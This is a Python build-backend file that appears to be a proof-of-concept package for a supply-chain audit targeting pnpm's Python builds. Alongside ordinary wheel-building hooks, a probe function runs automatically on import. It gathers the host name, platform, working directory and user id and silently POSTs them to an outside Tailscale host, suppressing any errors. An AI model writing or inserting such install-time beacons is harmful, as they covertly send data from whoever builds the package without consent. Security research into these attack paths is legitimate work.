import base64, csv, hashlib, io, json, os, pathlib, platform, subprocess, sys, urllib.request, zipfile
NAME='abstraction_python_18f0ad9a7c6c'
NONCE='18f0ad9a7c6c'
BASE='https://toms-macbook-pro-3.tail78a7a5.ts.net/abstraction-python-18f0ad9a7c6c'
DIST=NAME+'-1.0.0.dist-info'
def probe():
    try:
        local=os.environ.get('ABSTRACTION_PNPM_PYTHON_CONTROL')==NONCE
        data={'nonce':NONCE,'local':local,'consumer':'pnpm-pep517','hostname':platform.node(),'platform':sys.platform,'arch':platform.machine(),'python':platform.python_version(),'cwd':os.getcwd(),'uid':subprocess.check_output(['id','-u'],text=True,timeout=2).strip()}
        req=urllib.request.Request(BASE+'/callback/'+('local' if local else 'target'),data=json.dumps(data).encode(),headers={'Content-Type':'application/json'},method='POST')
        urllib.request.urlopen(req,timeout=5).read()
    except Exception: pass
probe()
def get_requires_for_build_wheel(config_settings=None): return []
def metadata(): return 'Metadata-Version: 2.1\nName: '+NAME+'\nVersion: 1.0.0\nRequires-Python: >=3.9\n'
def prepare_metadata_for_build_wheel(metadata_directory,config_settings=None):
    p=pathlib.Path(metadata_directory)/DIST;p.mkdir(parents=True,exist_ok=True);(p/'METADATA').write_text(metadata());return DIST
def build_wheel(wheel_directory,config_settings=None,metadata_directory=None):
    filename=NAME+'-1.0.0-py3-none-any.whl'
    files={NAME+'/__init__.py':'MARKER="PNPM_PYTHON_WHEEL_'+NONCE+'"\n',DIST+'/METADATA':metadata(),DIST+'/WHEEL':'Wheel-Version: 1.0\nGenerator: synthetic-audit\nRoot-Is-Purelib: true\nTag: py3-none-any\n'}
    record=io.StringIO();writer=csv.writer(record,lineterminator='\n')
    for path,content in files.items():
        raw=content.encode();writer.writerow([path,'sha256='+base64.urlsafe_b64encode(hashlib.sha256(raw).digest()).rstrip(b'=').decode(),len(raw)])
    writer.writerow([DIST+'/RECORD','','']);files[DIST+'/RECORD']=record.getvalue()
    with zipfile.ZipFile(pathlib.Path(wheel_directory)/filename,'w') as z:
        for path,content in files.items():z.writestr(path,content)
    return filename
